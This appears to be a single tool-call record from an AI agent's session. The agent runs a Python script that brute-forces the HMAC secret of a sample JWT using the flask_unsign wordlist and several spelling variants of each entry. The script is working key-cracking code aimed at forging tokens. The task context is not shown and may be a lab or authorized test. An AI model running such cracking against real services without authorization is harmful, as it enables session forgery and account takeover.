# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\nwl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\nfound=None\nn=0\nfor line in open(wl,'rb'):\n    w=line.rstrip(b'\\n').rstrip(b'\\r')\n    for k in (w, w.decode('utf-8','replace').replace('_',' ').encode('utf-8','replace'), w.decode('utf-8','replace').replace('_','-').encode('utf-8','replace'), w.decode('utf-8','replace').replace(' ','_').encode('utf-8','replace'), w.decode('utf-8','replace').replace(' ','-').encode('utf-8','replace')):\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    if found: break\nprint('attempts',n,'found',found)\nEOF","timeout":600},"identifier":"jwt_key_space_variants"}
```

